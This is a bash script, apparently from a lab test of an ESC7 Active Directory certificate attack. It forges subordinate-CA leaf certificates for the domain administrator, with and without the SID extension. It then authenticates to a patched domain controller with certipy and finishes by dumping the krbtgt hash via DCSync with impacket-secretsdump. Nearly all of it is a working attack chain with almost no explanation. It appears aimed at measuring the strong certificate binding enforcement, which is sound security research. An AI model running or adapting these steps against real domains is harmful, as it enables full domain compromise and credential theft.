#!/bin/bash
# 18b-707.sh - ESC7 forged leaves under the SubCA. The strong leaf carries the
# .25.2 SID extension plus the SAN UPN (PKINIT still name-binds at 707); the
# control carries the SAN UPN only. Auth on the patched DC at SCBE=2.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

cp LAB-CA01-CA.pfx root.pfx 2>/dev/null

say "0 forge leaf with SID extension plus SAN UPN"
python3 forge_subca_leaf.py subca.pfx root.pfx leaf-sid \
  --sid 'S-1-5-21-1111111111-2222222222-3333333333-500' \
  --upn 'administrator@lab.local' 2>&1 | tee forge-sid.txt

say "1 forge control leaf with SAN UPN only (no SID extension)"
python3 forge_subca_leaf.py subca.pfx root.pfx leaf-control \
  --upn 'administrator@lab.local' 2>&1 | tee forge-control.txt

say "2 serve the SubCA CRL and certificate over HTTP"
mkdir -p www; cp ca.crl subca.crt www/ 2>/dev/null
pkill -f 'http.server 8083' 2>/dev/null
setsid nohup python3 -m http.server 8083 --directory "$PWD/www" >/dev/null 2>&1 &
sleep 2
curl -s -o /dev/null -w 'CRL_HTTP=%{http_code}\n' http://10.0.0.50:8083/ca.crl | tee http-check.txt

say "3 carrier check"
for n in leaf-sid leaf-control; do
  openssl x509 -in "$n.pem" -outform DER > "$n.der" 2>/dev/null
  if xxd -p "$n.der" | tr -d '\n' | grep -q 06092b0601040182371902; then echo "$n SID_EXT=PRESENT"; else echo "$n SID_EXT=ABSENT"; fi
  if openssl x509 -in "$n.pem" -noout -text 2>/dev/null | grep -q 'othername: UPN'; then echo "$n SAN_UPN=PRESENT"; else echo "$n SAN_UPN=ABSENT"; fi
done | tee carrier.txt

say "4 auth at SCBE=2: SID extension leaf (expect TGT as administrator)"
KRB5CCNAME=/tmp/pfin/sid.ccache timeout 180 certipy auth -pfx leaf-sid.pfx \
  -username administrator -domain lab.local -dc-ip $D -ns $D 2>&1 | tee auth-sid.txt

say "5 auth at SCBE=2: SAN-only leaf (expect rejection)"
KRB5CCNAME=/tmp/pfin/control.ccache timeout 180 certipy auth -pfx leaf-control.pfx \
  -username administrator -domain lab.local -dc-ip $D -ns $D 2>&1 | tee auth-control.txt

say "6 DCSync proof with the SID leaf TGT"
KRB5CCNAME=/tmp/pfin/sid.ccache timeout 180 impacket-secretsdump -k -no-pass \
  -just-dc-user krbtgt -dc-ip $D 'lab.local/administrator@dc01.lab.local' 2>&1 | tee dcsync.txt

echo "RESULT: ROW18_AUTH_DONE"
